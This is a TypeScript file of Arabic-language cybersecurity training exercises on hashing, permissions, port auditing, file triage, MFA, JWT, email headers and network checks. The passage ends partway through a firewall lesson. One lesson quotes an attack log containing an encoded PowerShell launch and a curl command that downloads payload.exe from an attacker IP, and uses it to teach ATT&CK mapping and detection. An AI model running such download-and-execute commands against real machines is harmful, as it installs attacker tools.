import type { HandsOnGuide } from '../types/academy';

export const HANDS_ON_A: Record<string, HandsOnGuide> = {
  'm1-l1': {
    goal: 'هتعمل بإيدك اختبار عملي يثبت ركائز CIA Triad: تحسب بصمة SHA-256 لملف، وتغيّر حرف واحد عشان تشوف إزاي Integrity بتتكشف، وتقفل صلاحية القراءة عشان تطبّق Confidentiality.',
    whereToPractice: 'Terminal على Ubuntu / WSL (أو Git Bash على Windows). افتح قائمة التطبيقات وابحث عن Terminal، أو اضغط Ctrl+Alt+T على Ubuntu.',
    steps: [
      {
        title: 'اعمل مجلد تدريب وملف تجريبي بسيط',
        instruction:
          'الأول اعمل مجلد خاص بيك عشان متلعبش في ملفات جهازك الأساسية، واكتب جواه جملة بسيطة في ملف اسمه invoice.txt.',
        command: `mkdir -p ~/cyber-lab && cd ~/cyber-lab
echo "Amount: 1000 EGP - Account: 4410" > invoice.txt
cat invoice.txt`,
        expectedOutput: `Amount: 1000 EGP - Account: 4410`,
        explanation:
          'الأمر mkdir -p بينشئ المجلد، و cd بيدخلك جواه، وعلامة > بتحفظ النص جوه الملف، و cat بتعرض محتواه عشان تتأكد إنه اتكتب صح.',
      },
      {
        title: 'احسب البصمة الرقمية (Integrity) واحفظها',
        instruction:
          'دلوقتي احسب قيمة SHA-256 للملف قبل أي تعديل. دي البصمة الأصلية اللي بتضمن إن البيانات متغيرتش.',
        command: `sha256sum invoice.txt > invoice.sha256
cat invoice.sha256`,
        expectedOutput: `a9c4b2...  invoice.txt`,
        explanation:
          'sha256sum بيطلع بصمة فريدة من 64 حرف هيكسادسيمال (على حسب النص بالظبط). حفظناها في ملف invoice.sha256 عشان نراجع عليها بعد شوية.',
      },
      {
        title: 'عدّل رقم واحد وشوف كشف التلاعب فورًا',
        instruction:
          'نفترض إن مهاجم غيّر قيمة الفاتورة من 1000 إلى 9000. طبّق التعديل وارجع افحص البصمة.',
        command: `echo "Amount: 9000 EGP - Account: 4410" > invoice.txt
sha256sum -c invoice.sha256`,
        expectedOutput: `invoice.txt: FAILED
sha256sum: WARNING: 1 computed checksum did NOT match`,
        explanation:
          'الفلاج -c معناها check (قارن البصمة الحالية بالبصمة المحفوظة). تغيير حرف واحد فقط دمّر التطابق وكشف ضرب ركيزة Integrity فورًا.',
      },
      {
        title: 'اقفل صلاحية القراءة على غيرك (Confidentiality)',
        instruction:
          'غيّر صلاحيات الملف بحيث المالك فقط يقرأه ويعدّل عليه، وأي مستخدم تاني على نفس الجهاز يتمنع.',
        command: `chmod 600 invoice.txt
ls -l invoice.txt`,
        expectedOutput: `-rw------- 1 user user 35 ... invoice.txt`,
        explanation:
          'الرقم 600 معناه قراءة+كتابة للمالك فقط (-rw-------)، ومفيش أي صلاحية للمجموعة أو باقي المستخدمين. ده تطبيق مباشر لركيزة Confidentiality.',
      },
    ],
    commonMistake:
      'إنك تحفظ ملف البصمة invoice.sha256 في نفس المكان اللي المهاجم يقدر يعدّل فيه؛ في الشغل الحقيقي البصمة الأصلية بتتحفظ في نظام منفصل أو قاعدة بيانات للقراءة فقط.',
    selfCheck: {
      question: 'لو حد أضاف مسافة واحدة فاضية في آخر invoice.txt، إيه اللي هيحصل لما تشغّل sha256sum -c؟',
      answer: 'هيطلع FAILED فورًا لأن SHA-256 حساس لأي تغيير حتى لو مسافة واحدة أو سطر فاضي.',
    },
  },
  'm1-l2': {
    goal: 'هتتعلم تشوف بعينك نظام AAA شغال على جهازك: تعرف هويتك وصلاحياتك (Authentication & Authorization) وتطلع سجل عملياتك الحقيقي (Accounting).',
    whereToPractice: 'Terminal على Ubuntu / WSL (وفيه بديل Windows مكتوب في الخطوة الأولى).',
    steps: [
      {
        title: 'افحص هويتك والمجموعات المصرح لك بيها',
        instruction:
          'اكتب أمر id في Linux (أو whoami /groups في PowerShell على Windows) عشان تعرف النظام شايفك مين ومعاك صلاحيات إيه.',
        command: `id
# على Windows PowerShell:
# whoami /groups`,
        expectedOutput: `uid=1000(ahmed) gid=1000(ahmed) groups=1000(ahmed),27(sudo)`,
        explanation:
          'النتيجة بتوضح رقم المستخدم (uid=1000) والمجموعات. وجودك جوه مجموعة sudo (أو Administrators على Windows) معناه Authorization أعلى — تقدر تنفذ أوامر إدارة النظام.',
      },
      {
        title: 'جرّب عملية محمية وشوف قرار Authorization',
        instruction:
          'حاول تقرأ ملف كلمات المرور المشفر /etc/shadow من غير sudo وبعدين افهم رسالة الرفض.',
        command: `cat /etc/shadow`,
        expectedOutput: `cat: /etc/shadow: Permission denied`,
        explanation:
          'إنت داخل بحسابك (Authentication نجح)، لكن النظام رفض قراءة الملف لأن حسابك العادي مش مخوّل (Authorization منعك). ده ضابط Preventive شغال صح.',
      },
      {
        title: 'افتح سجل المحاسبة (Accounting Log)',
        instruction:
          'اعرض آخر عمليات تسجيل الدخول على الجهاز عشان تشوف إزاي النظام بيوثق مين دخل وإمتى.',
        command: `last -n 5`,
        expectedOutput: `ahmed    pts/0   127.0.0.1   Mon Dec 23 10:12   still logged in`,
        explanation:
          'الأمر last بيقرأ سجل الدخول وبيعرض اسم المستخدم، نوع الطرفية، عنوان IP اللي دخل منه، وتوقيت الدخول. ده ضابط Detective بيحقق ركيزة Accounting.',
      },
    ],
    commonMistake:
      'الخلط بين Authentication وAuthorization: لو كلمة السر صح ودخلت الموقع بس جالك 403 Forbidden لما فتحت لوحة الأدمن، المشكلة مش في تسجيل الدخول — ده رفض Authorization.',
    selfCheck: {
      question: 'أمر last -n 5 بيحقق أنهي حرف من AAA وأنهي نوع ضابط؟',
      answer: 'بيحقق Accounting (توثيق النشاط) ويُصنف كضابط Detective / Technical.',
    },
  },
  'm1-l3': {
    goal: 'هتتعلم تنفذ تغيير آمن على ملف إعدادات بالطريقة الصح: تاخد نسخة احتياطية قبل ما تلمسه، تشوف الفرق بـ diff، وتجهز أمر Rollback يرجع كل حاجة زي ما كانت.',
    whereToPractice: 'Terminal على Ubuntu / WSL.',
    steps: [
      {
        title: 'اعمل ملف إعدادات تجريبي وخذ نسخة قبل التعديل',
        instruction:
          'قبل أي تعديل حقيقي على سيرفر أو Firewall، لازم تاخد نسخة Backup بالتاريخ عشان تقدر ترجع لها في ثواني.',
        command: `mkdir -p ~/change-lab && cd ~/change-lab
printf "PermitRootLogin yes\nPasswordAuthentication yes\n" > sshd_test.conf
cp sshd_test.conf sshd_test.conf.bak`,
        expectedOutput: `(ينفّذ بصمت وينشئ sshd_test.conf و sshd_test.conf.bak)`,
        explanation:
          'استخدام cp بيعمل نسخة مطابقة باسم .bak كخطة رجوع (Rollback Plan) جاهزة قبل ما تلمس الإعداد الأصلي.',
      },
      {
        title: 'طبّق التعديل وقارن القديم بالجديد',
        instruction:
          'عدّل الإعداد لإغلاق دخول root (مبدأ Least Privilege)، وبعدها شغّل diff -u عشان تراجع بالظبط إيه اللي اتغير.',
        command: `printf "PermitRootLogin no\nPasswordAuthentication yes\n" > sshd_test.conf
diff -u sshd_test.conf.bak sshd_test.conf`,
        expectedOutput: `--- sshd_test.conf.bak
+++ sshd_test.conf
@@ -1,2 +1,2 @@
-PermitRootLogin yes
+PermitRootLogin no
 PasswordAuthentication yes`,
        explanation:
          'علامة الناقص (-) معناها السطر القديم اللي اتشال، وعلامة الزائد (+) معناها السطر الجديد. كده بتراجع التغيير قبل ما تنشره في الإنتاج (Change Management).',
      },
      {
        title: 'جرّب خطة الرجوع الفوري (Rollback)',
        instruction:
          'تخيل إن التغيير عطّل الخدمة؛ نفّذ أمر الاستعادة وتأكد إن الملف رجع لحالته الأصلية.',
        command: `cp sshd_test.conf.bak sshd_test.conf && cat sshd_test.conf`,
        expectedOutput: `PermitRootLogin yes
PasswordAuthentication yes`,
        explanation:
          'الرجوع السريع بالنسخة الأصلية بيحمي Availability لو حصل خطأ غير متوقع وقت التنفيذ.',
      },
    ],
    commonMistake:
      'إنك تعدّل على ملف الإنتاج مباشرة من غير ما تحتفظ بنسخة قبلها ولا تحضر أمر Rollback مكتوب وجاهز قبل ما تبدأ.',
  },
  'm2-l1': {
    goal: 'هتتعلم ترسم سطح الهجوم (Attack Surface) لجهازك إنت شخصيًا وتفرق بين خدمة داخلية مقفولة وخدمة مكشوفة على الشبكة.',
    whereToPractice: 'Terminal على Ubuntu/WSL أو PowerShell على Windows.',
    steps: [
      {
        title: 'اعرض كل المنافذ المفتوحة حاليًا على جهازك',
        instruction:
          'على Linux/WSL اكتب ss -tuln. لو شغال على Windows افتح PowerShell كمسؤول واكتب الأمر التاني.',
        command: `ss -tuln
# على Windows PowerShell:
# Get-NetTCPConnection -State Listen | Select LocalAddress,LocalPort`,
        expectedOutput: `Netid State  Local Address:Port  Peer Address:Port
tcp   LISTEN 127.0.0.1:5432      0.0.0.0:*
tcp   LISTEN 0.0.0.0:22          0.0.0.0:*`,
        explanation:
          'الفلاجات -t (TCP) و -u (UDP) و -l (Listening) و -n (أرقام بدل أسماء). العمود الأهم هو Local Address:Port.',
      },
      {
        title: 'ميّز بين 127.0.0.1 و 0.0.0.0',
        instruction:
          'بص على كل سطر في الناتج وصنفه: أي سطر مكتوب فيه 127.0.0.1 معناه محلي على جهازك فقط. أي سطر فيه 0.0.0.0 أو ::: معناه بيستقبل من الشبكة.',
        command: `ss -tuln | grep "0.0.0.0:"`,
        expectedOutput: `tcp   LISTEN 0.0.0.0:22   0.0.0.0:*`,
        explanation:
          'المنافذ المرتبطة بـ 0.0.0.0 هي الجزء الأخطر من Attack Surface لأن أي جهاز على نفس الشبكة (أو الإنترنت لو مفيش Firewall) يقدر يوصل لها.',
      },
      {
        title: 'اعرف اسم البرنامج اللي فاتح المنفذ',
        instruction:
          'ضيف الفلاج -p مع sudo عشان تعرف أنهي عملية بالظبط مسؤولة عن كل منفذ مفتوح وتقرر هل محتاجها ولا لأ.',
        command: `sudo ss -tulnp`,
        expectedOutput: `tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=842,fd=3))`,
        explanation:
          'كده عرفت إن منفذ 22 فاتحه برنامج sshd ورقم عمليته pid=842. تقليص سطح الهجوم بيبدأ بإيقاف أي خدمة غير ضرورية.',
      },
    ],
    commonMistake:
      'إنك تشوف قاعدة بيانات أو خدمة تطوير شغالة على 0.0.0.0 وتسيبها مفتوحة للكل بدل ما تقفلها على 127.0.0.1 فقط.',
  },
  'm2-l2': {
    goal: 'هتتعلم تفحص أي ملف مشبوه بأمان من غير ما تشغّله أبدًا (Static Triage): تعرف نوعه الحقيقي، تحسب بصمته، وتبحث عنها على VirusTotal.',
    whereToPractice: 'Terminal على Ubuntu / WSL + متصفح الويب (موقع virustotal.com).',
    steps: [
      {
        title: 'تأكد من نوع الملف الحقيقي بعيدًا عن الامتداد',
        instruction:
          'المهاجمين بيسموا برامج خبيثة invoice.pdf.exe أو يغيروا الامتداد لـ .pdf. أمر file بيفحص الهيدر الداخلي للملف (Magic Bytes) من غير ما يشغّله.',
        command: `echo "#!/bin/bash" > fake_invoice.pdf
echo "echo test" >> fake_invoice.pdf
file fake_invoice.pdf`,
        expectedOutput: `fake_invoice.pdf: Bourne-Again shell script, ASCII text executable`,
        explanation:
          'رغم إن اسمه ينتهي بـ .pdf، أمر file كشف إنه سكربت تنفيذي مش ملف PDF حقيقي. أبدًا متثقش في الامتداد بس.',
      },
      {
        title: 'احسب SHA-256 وافحصه من غير رفع الملف لو حساس',
        instruction:
          'اعرض بصمة الملف، وبعدين افتح virustotal.com في المتصفح ← اضغط تبويب Search ← الصق البصمة (Hash) فقط.',
        command: `sha256sum fake_invoice.pdf`,
        expectedOutput: `d41d8cd9...  fake_invoice.pdf`,
        explanation:
          'ميزة البحث بالبصمة (Hash) إنك متسربش ملفات الشركة السرية لخدمة عامة، وفي نفس الوقت تعرف فورًا هل أكثر من 70 محرك حماية صنفوه كـ Malware ولا لأ.',
      },
      {
        title: 'استخرج النصوص المقروءة بحثًا عن روابط أو أوامر',
        instruction:
          'استخدم أمر strings لاستخراج أي نصوص بطول 6 حروف أو أكتر جوه الملف من غير تشغيله.',
        command: `strings -n 6 fake_invoice.pdf`,
        expectedOutput: `#!/bin/bash
echo test`,
        explanation:
          'في العينات الحقيقية (جوه بيئة معزولة فقط) أمر strings بيطلع روابط C2، أسماء ملفات، أو أوامر PowerShell مخفية.',
      },
    ],
    commonMistake:
      'إنك تدبل كليك على ملف مريب عشان "تشوف فيه إيه"، أو ترفع مستندات شغل سرية مباشرة على VirusTotal بدل البحث بالـ Hash فقط.',
  },
  'm2-l3': {
    goal: 'هتتعلم تاخد سجل هجوم حقيقي وتربط كل سطر فيه باسم المرحلة وتقنية MITRE ATT&CK المناسبة عشان تفهم المهاجم عمل إيه خطوة بخطوة.',
    whereToPractice: 'متصفح الويب (attack.mitre.org) + محرر نصوص لتوثيق المصفوفة.',
    steps: [
      {
        title: 'اقرأ السطرين دول وحلّل سلوكهم',
        instruction:
          'افتح موقع attack.mitre.org في تبويب جانبي، وبعدها بص على الأثر ده اللي ظهر على جهاز موظف بعد فتح مرفق بريد:',
        command: `Line 1: WINWORD.EXE -> powershell.exe -enc SQBFAFgA...
Line 2: curl.exe http://198.51.100.45/payload.exe -o C:\\Temp\\upd.exe`,
        expectedOutput: `Line 1: Execution (PowerShell المشفر)
Line 2: Command & Control / Ingress Tool Transfer`,
        explanation:
          'خروج powershell.exe من برنامج Word علامة كلاسيكية على ماكرو خبيث (Initial Access → Execution)، وخطوة curl بتنزّل أداة إضافية من سيرفر المهاجم.',
      },
      {
        title: 'ابحث عن رقم التقنية (Technique ID) في MITRE ATT&CK',
        instruction:
          'في مربع البحث داخل attack.mitre.org اكتب PowerShell ثم اكتب Ingress Tool Transfer وسجّل المعرّفات الرسمية.',
        command: `T1566.001  -> Phishing: Spearphishing Attachment
T1059.001  -> Command and Scripting Interpreter: PowerShell
T1105      -> Ingress Tool Transfer`,
        expectedOutput: `تم ربط كل حدث بتكتيك ومعرّف T-ID رسمي قابل للاستخدام في قواعد SIEM.`,
        explanation:
          'استخدام معرّفات زي T1059.001 بيخلّي فريق SOC كله يتكلم بلغة تقنية واحدة موحدة ويدخل في قواعد الرصد والتقارير.',
      },
      {
        title: 'استخرج الـ IoCs واكتب قاعدة سلوك (TTP)',
        instruction:
          'افصل بين القيم السريعة (IoCs: عنوان IP والرابط) وبين السلوك الأصعب على المهاجم (TTP: تشغيل Word لأمر PowerShell).',
        command: `IoC (سهل تغييره): 198.51.100.45 , upd.exe
TTP (قاعدة قوية): parent_process = WINWORD.EXE AND child_process = powershell.exe`,
        expectedOutput: `قاعدة رصد بتكشف الهجوم حتى لو المهاجم غيّر عنوان الـ IP.`,
        explanation:
          'لو حظرت IP بس المهاجم هيبدله في ثانية، أما لو رصدت سلوك WINWORD ← PowerShell هتمسكه حتى لو غيّر السيرفر والملف.',
      },
    ],
    commonMistake:
      'إن المحلل المبتدئ يحفظ أسماء مراحل Kill Chain للامتحان لكن لما يشوف Log حقيقي ميقدرش يربطه برقم تقنية أو يطلع قاعدة كشف.',
  },
  'm3-l1': {
    goal: 'هتتعلم تعمل تدقيق أمني حقيقي لحساباتك الأساسية، تختار عامل MFA مقاوم للتصيد، وتفحص هل إيميلك اتسرب في اختراقات سابقة ولا لأ.',
    whereToPractice: 'متصفح الويب (haveibeenpwned.com) + إعدادات الأمان في حساب Google/Microsoft.',
    steps: [
      {
        title: 'افحص هل إيميلك ظهر في تسريبات كلمات مرور',
        instruction:
          'افتح الموقع الرسمي haveibeenpwned.com، اكتب إيميلك واضغط pwned?. متكتبش كلمة مرورك أبدًا في أي موقع خارجي.',
        command: `https://haveibeenpwned.com/`,
        expectedOutput: `Good news — no pwnage found!  (أو قائمة المواقع التي تسربت بياناتها وتاريخ كل تسريب)`,
        explanation:
          'لو ظهر تسريب قديم معناه المهاجمين ممكن يجربوا نفس كلمة السر على مواقع تانية (Credential Stuffing)؛ غيرها فورًا لو بتستخدمها في أي حساب تاني.',
      },
      {
        title: 'بدّل SMS بـ Authenticator App أو Passkey',
        instruction:
          'ادخل إعدادات الأمان في حسابك الأساسي ← 2-Step Verification ← اختار Authenticator App (زي Bitwarden أو Google Authenticator) أو Passkey، وامسح رقم الموبايل كعامل وحيد لو متاح.',
        command: `Settings -> Security -> 2-Step Verification -> Passkeys / Authenticator App`,
        expectedOutput: `كود متغير من 6 أرقام كل 30 ثانية (TOTP) أو مفتاح Passkey مرتبط بنطاق الموقع فقط.`,
        explanation:
          'رسائل SMS عرضة لهجمات SIM Swapping. أما Passkeys/FIDO2 فمرتبطة بالنطاق الحقيقي للموقع فبتفشل حتى لو دخلت رابط تصيد بالغلط.',
      },
      {
        title: 'اختبر قوة كلمة المرور بحساب الطول (Entropy)',
        instruction:
          'اعمل Passphrase من 4–5 كلمات عشوائية طويلة بدل كلمة قصيرة برموز معقدة. احفظها داخل Password Manager (زي Bitwarden أو KeePassXC).',
        command: `ضعيف: Ahmed@2025 (10 حروف - سهل التخمين بالقاموس)
قوي:  river-copper-planet-socket-92 (29 حرف عشوائي)`,
        expectedOutput: `كل موقع ليه كلمة مرور فريدة مش متكررة في أي حساب تاني.`,
        explanation:
          'الطول + العشوائية أهم بكتير من إضافة @ أو ! في آخر اسمك؛ وتكرار كلمة مرور واحدة بيخلي اختراق موقع واحد يفتح كل حساباتك.',
      },
    ],
    commonMistake:
      'استخدام نفس كلمة المرور القوية في 10 مواقع مختلفة، أو قبول إشعارات MFA Push اللي بتيجي فجأة على الموبايل من غير ما تكون بتسجّل دخول فعليًا (MFA Fatigue).',
  },
  'm3-l2': {
    goal: 'هتتعلم تقرأ رابط OAuth 2.0 الحقيقي وتفك ترميز توكن JWT تجريبي (من غير أسرار) عشان تفهم الصلاحيات (RBAC/Scopes) جوه التطبيقات الحديثة.',
    whereToPractice: 'Terminal (أمر base64/python3) أو متصفح الويب على موقع jwt.io (استخدم توكن تجريبي فقط مش توكن حسابك!).',
    steps: [
      {
        title: 'حلّل عناصر رابط تسجيل الدخول بـ OAuth 2.0',
        instruction:
          'بص على الرابط ده لما موقع يطلب "تسجيل الدخول عبر Google" واقرأ كل معامل (Parameter) بعد علامة الاستفهام:',
        command: `https://idp.example.com/authorize?
  response_type=code&
  client_id=academy_app&
  redirect_uri=https://app.example.com/callback&
  scope=openid%20profile&
  state=9f3a8c2e1b7d`,
        expectedOutput: `code = تفويض مؤقت آمن (مش توكن مكشوف في الرابط)
state = رمز عشوائي يمنع هجوم CSRF`,
        explanation:
          'لازم دايمًا تتحقق من redirect_uri إن النطاق تابع للموقع الرسمي، وإن scope مش بيطلب صلاحيات زايدة عن الحاجة (مثل حذف الملفات أو قراءة الإيميل لو إنت بتسجل دخول بس).',
      },
      {
        title: 'فك الجزء الأوسط (Payload) من JWT تجريبي بأمان',
        instruction:
          'توكن JWT عبارة عن 3 أجزاء مفصولة بنقطة: Header.Payload.Signature. فك ترميز Payload بأمر python3 عشان تتأكد إن Base64 مش تشفير!',
        command: `python3 -c 'import base64; p="eyJzdWIiOiJ1c2VyNDMiLCJyb2xlIjoic3R1ZGVudCIsImV4cCI6MTkwMDAwMDAwMH0"; print(base64.urlsafe_b64decode(p+"==").decode())'`,
        expectedOutput: `{"sub":"user43","role":"student","exp":1900000000}`,
        explanation:
          'أي شخص معاه JWT يقدر يقرأ محتوى Payload بسهولة لأنه Base64Url فقط مش مشفر! عشان كده ممنوع تحط كلمة مرور جواه، والأمان الحقيقي في إن السيرفر يتحقق من التوقيع Signature قبل ما يصدق "role".',
      },
      {
        title: 'صمّم مصفوفة RBAC سليمة لموقع مدرسة',
        instruction:
          'اكتب 3 أدوار وحدد صلاحية القراءة/الكتابة/الحذف لكل دور حسب أقل صلاحية مطلوبة (Least Privilege):',
        command: `Student:   read_lessons, submit_quiz
Teacher:   read_lessons, grade_quiz, create_lesson
Admin:     manage_users, view_audit_logs (مع MFA إجباري)`,
        expectedOutput: `فصل واضح للصلاحيات بدون منح حساب المدرس صلاحية Admin.`,
        explanation:
          'تجميع الصلاحيات جوه أدوار RBAC بيخلي المراجعة الدورية (Access Review) وسحب الصلاحيات عند مغادرة الموظف أسرع وأدق.',
      },
    ],
    commonMistake:
      'إن مبرمج يحط role داخل JWT ويثق فيه من غير التحقق من التوقيع الرقمي (Signature) على السيرفر، أو يسيب التوكن صالح للأبد من غير وقت انتهاء exp.',
  },
  'm3-l3': {
    goal: 'هتتعلم تفتح الهيدر الأصلي لأي رسالة إيميل في Gmail وتفحص 4 حقول محددة عشان تكشف انتحال المرسل (Phishing/Spoofing) بنفسك.',
    whereToPractice: 'حساب Gmail / Outlook في المتصفح (افتح أي رسالة إعلانية أو رسمية وصلتك).',
    steps: [
      {
        title: 'افتح الرسالة الأصلية (Show Original)',
        instruction:
          'جوه Gmail افتح الرسالة ← اضغط التلات نقط (⋮) اللي جنب زر الرد ← اختار Show original (عرض الرسالة الأصلية).',
        command: `Gmail -> Open Email -> More (⋮) -> Show original`,
        expectedOutput: `صفحة فيها جدول SPF / DKIM / DMARC وتحته النص الخام للـ Headers.`,
        explanation:
          'الاسم اللي بيظهر في صندوق الوارد (Display Name) سهل جدًا أي حد يزوره؛ الحقيقة التقنية موجودة دايمًا جوه الهيدر الأصلي.',
      },
      {
        title: 'افحص نتيجة التحقق الثلاثي SPF وDKIM وDMARC',
        instruction:
          'في أعلى الصفحة (أو بالبحث بـ Ctrl+F عن Authentication-Results) اتأكد إن القيم التلاتة PASS ومطابقة لنطاق الشركة الحقيقي.',
        command: `Authentication-Results: mx.google.com;
  spf=pass smtp.mailfrom=github.com;
  dkim=pass header.d=github.com;
  dmarc=pass (p=REJECT) header.from=github.com`,
        expectedOutput: `spf=pass + dkim=pass + dmarc=pass على نفس النطاق الأصلي.`,
        explanation:
          'SPF بيتأكد إن السيرفر اللي بعت الإيميل مسموح له يبعت باسم النطاق. DKIM بيتأكد إن الرسالة متلعبش فيها في الطريق. DMARC بيحط السياسة الصارمة (p=reject).',
      },
      {
        title: 'قارن From بـ Reply-To وReturn-Path',
        instruction:
          'اضغط Ctrl+F وابحث عن Reply-To و Return-Path وقارن النطاق اللي بعد علامة @.',
        command: `From: "IT Support" <support@company-secure.com>
Reply-To: attacker99@free-mail-box.xyz   <-- علامة خطر!`,
        expectedOutput: `تطابق النطاق في الرسائل الشرعية، واختلاف مريب في رسائل التصيد.`,
        explanation:
          'المهاجم ساعات بيبعت من عنوان شبه الأصلي لكن بيحوّل Reply-To لحسابه الشخصي عشان ردك يوصله هو. قبل ما تدوس أي رابط قف بالماوس عليه (Hover) واقرأ النطاق الفعلي.',
      },
    ],
    commonMistake:
      'الاعتماد على علامة القفل الأخضر أو الشعار المرسوم جوه الإيميل كدليل إن الرسالة رسمية؛ المهاجم بينسخ نفس اللوجو بالظبط.',
  },
  'm4-l1': {
    goal: 'هتتعلم تطلع عنوان IP والـ Subnet Mask والبوابة (Default Gateway) لجهازك، وتفحص الوصول لموقع، وتحسب عدد الأجهزة جوه شبكة /24.',
    whereToPractice: 'Terminal على Ubuntu/WSL أو Command Prompt / PowerShell على Windows.',
    steps: [
      {
        title: 'اعرض إعدادات الشبكة الخاصة بجهازك',
        instruction:
          'شغّل ip addr على Linux أو ipconfig على Windows ودور على عنوان IPv4 وSubnet Mask.',
        command: `ip -4 addr show
# على Windows:
# ipconfig`,
        expectedOutput: `inet 192.168.1.15/24 brd 192.168.1.255 scope global eth0`,
        explanation:
          'النطاق /24 هو نفسه 255.255.255.0، ومعناه إن أول 3 أرقام (192.168.1) عنوان الشبكة وآخر رقم هو عنوان الجهاز. الشبكة دي تشيل 254 جهاز فعلي (من .1 لـ .254).',
      },
      {
        title: 'تأكد من البوابة الافتراضية (Default Gateway)',
        instruction:
          'شغّل ip route على Linux عشان تعرف عنوان الراوتر اللي بيخرجك للإنترنت.',
        command: `ip route`,
        expectedOutput: `default via 192.168.1.1 dev eth0`,
        explanation:
          'أي بيانات رايحة لعنوان برّه شبكتك المحلية (192.168.1.x) بتتبعت الأول للبوابة 192.168.1.1. ده مهم جدًا لما تحقق في هجمات ARP Spoofing.',
      },
      {
        title: 'اختبر الاتصال الأساسي وراجع أهم المنافذ',
        instruction:
          'ابعت 3 رسائل ICMP لـ 1.1.1.1 عشان تتأكد من الوصول، وبعدين اختبر معرفة رقم المنفذ بالخدمة:',
        command: `ping -c 3 1.1.1.1
# على Windows: ping -n 3 1.1.1.1`,
        expectedOutput: `3 packets transmitted, 3 received, 0% packet loss, time ... ms`,
        explanation:
          'عدم فقدان الحزم (0% packet loss) معناه المسار شغال سليم. احفظ المنافذ الحرجة دي: 22 (SSH)، 53 (DNS)، 80 (HTTP)، 443 (HTTPS)، 445 (SMB)، 3389 (RDP).',
      },
    ],
    commonMistake:
      'الخلط بين Public IP (عنوان الراوتر اللي الإنترنت شايفه) وPrivate IP (زي 192.168.x.x أو 10.x.x.x اللي جوه شبكتك فقط).',
  },
  'm4-l2': {
    goal: 'هتتعلم تلتقط حزمة DNS حقيقية جوه Wireshark، تفلترها صح من وسط آلاف الحزم، وتقرأ سؤال المتصفح ورد السيرفر بنفسك.',
    whereToPractice: 'تطبيق Wireshark الرسمي (نزله من صفحة الأدوات الرسمية) على جهازك المحلي فقط.',
    steps: [
      {
        title: 'افتح Wireshark واختر كارت الشبكة النشط',
        instruction:
          'افتح Wireshark ← هتلاقي قائمة كروت الشبكة وجنب كل واحد رسم بياني متعرج (Waveform). اعمل دبل كليك على الكارت اللي بيتحرك (Wi-Fi أو Ethernet).',
        command: `Wireshark -> Double-click Wi-Fi / Ethernet interface`,
        expectedOutput: `تبدأ الحزم تنزل في الجدول بألوان مختلفة (الأزرق فاتح لـ DNS، الأخضر لـ HTTP، إلخ).`,
        explanation:
          'الرسم البياني المتعرج بيعرفك أنهي كارت عليه ترافيك فعلي دلوقتي عشان متلتقطش على كارت فاضي.',
      },
      {
        title: 'ولّد استعلام DNS بسيط وأوقف الالتقاط',
        instruction:
          'سيب Wireshark شغال وافتح Terminal اكتب الأمر اللي تحت، وبعد ما يخلص ارجع لـ Wireshark واضغط المربع الأحمر (Stop) في الشريط العلوي.',
        command: `nslookup example.com`,
        expectedOutput: `Name:    example.com
Address: 93.184.215.14`,
        explanation:
          'الخطوة دي عملت طلب DNS حقيقي على جهازك عشان نلاقي أثره وسط الحزم بدون أي نشاط غير قانوني.',
      },
      {
        title: 'طبّق Display Filter وافتح تفاصيل الحزمة',
        instruction:
          'في شريط الفلتر فوق الجدول اكتب الفلتر اللي تحت واضغط Enter. لما يظهر السطرين (query و response) اضغط على رد السيرفر وافتح سهم Domain Name System (response).',
        command: `dns.qry.name == "example.com"`,
        expectedOutput: `1) Standard query A example.com
2) Standard query response A example.com A 93.184.215.14`,
        explanation:
          'لاحظ إن الفلتر خفّى آلاف الحزم وساب المطلوب بس. جوه القسم السفلي هتلاقي IP المصدر، IP سيرفر DNS، وعنوان الموقع اللي رجع. (لو الحزمة كانت HTTPS، هتقدر تشوف SNI لكن مش هتقرأ محتوى البيانات لأنها مشفرة).',
      },
    ],
    commonMistake:
      'إنك تستخدم Capture Filter في شريط Display Filter أو تنسى تضغط Enter، أو تتفاجئ إن ترافيك HTTPS غير مقروء وتفتكر الأداة باظت — هو غير مقروء بسبب تشفير TLS.',
  },
  'm4-l3': {
    goal: 'هتتعلم تكشف علامات ARP Spoofing على شبكتك المحلية وتتحقق من تفعيل HSTS على موقع HTTPS باستخدام أدوات النظام.',
    whereToPractice: 'Terminal على Ubuntu / WSL أو PowerShell على Windows.',
    steps: [
      {
        title: 'اعرض جدول ARP وراقب تكرار الـ MAC Address',
        instruction:
          'شغّل ip neigh (Linux) أو arp -a (Windows). دور على عناوين IP مختلفة بتشترك في نفس عنوان MAC.',
        command: `ip neigh show
# على Windows:
# arp -a`,
        expectedOutput: `192.168.1.1 dev eth0 lladdr aa:bb:cc:11:22:33 REACHABLE
192.168.1.25 dev eth0 lladdr aa:bb:cc:44:55:66 STALE`,
        explanation:
          'في الوضع الطبيعي كل جهاز (وخاصة الراوتر 192.168.1.1) ليه MAC مختلف. لو جهاز تاني خد نفس MAC الراوتر فده مؤشر قوي على ARP Spoofing / MITM.',
      },
      {
        title: 'تحقق من الرد الحقيقي لنطاق موقع باستخدام DNS',
        instruction:
          'اقرأ عنوان IP اللي راجع من DNS بتاعك وقارنه بالرد من سيرفر موثوق زي 1.1.1.1 عشان تلاحظ أي DNS Spoofing.',
        command: `nslookup example.com 1.1.1.1`,
        expectedOutput: `Server:  1.1.1.1
Address: 1.1.1.1#53
Non-authoritative answer:
Name:    example.com`,
        explanation:
          'استعلام النطاق من Resolver موثوق مباشرة (أو عبر DNS over HTTPS / DNSSEC) بيحميك من تلاعب الشبكات العامة.',
      },
      {
        title: 'افحص حماية HTTPS / HSTS برأس الاستجابة',
        instruction:
          'شغّل curl -sI على أي موقع رسمي (مثال example.com) ودور على سطر Strict-Transport-Security.',
        command: `curl -sI https://example.com | grep -i "strict-transport"`,
        expectedOutput: `strict-transport-security: max-age=31536000; includeSubDomains`,
        explanation:
          'وجود الهيدر ده بيجبر المتصفح يتكلم HTTPS دايمًا وبيحبط هجمات SSL Stripping / MITM على الشبكات العامة.',
      },
    ],
    commonMistake:
      'الظن إن شبكة واي فاي مقفولة بباسورد في كافيه معناها الترافيك آمن من MITM — أي عميل على نفس الشبكة يقدر يشوف الحزم غير المشفرة.',
  },
  'm5-l1': {
    goal: 'هتتعلم تضبط جدار حماية UFW على Ubuntu خطوة بخطوة بمبدأ Default Deny، من غير ما تقفل نفسك برّه السيرفر.',
    whereToPractice: 'Ubuntu / WSL أو جهاز Ubuntu وهمي داخل VirtualBox (متطبقهاش على سيرفر شركة من غير اختبار).',
    steps: [
      {
        title: 'افحص الحالة الحالية قبل أي تعديل',
        instruction:
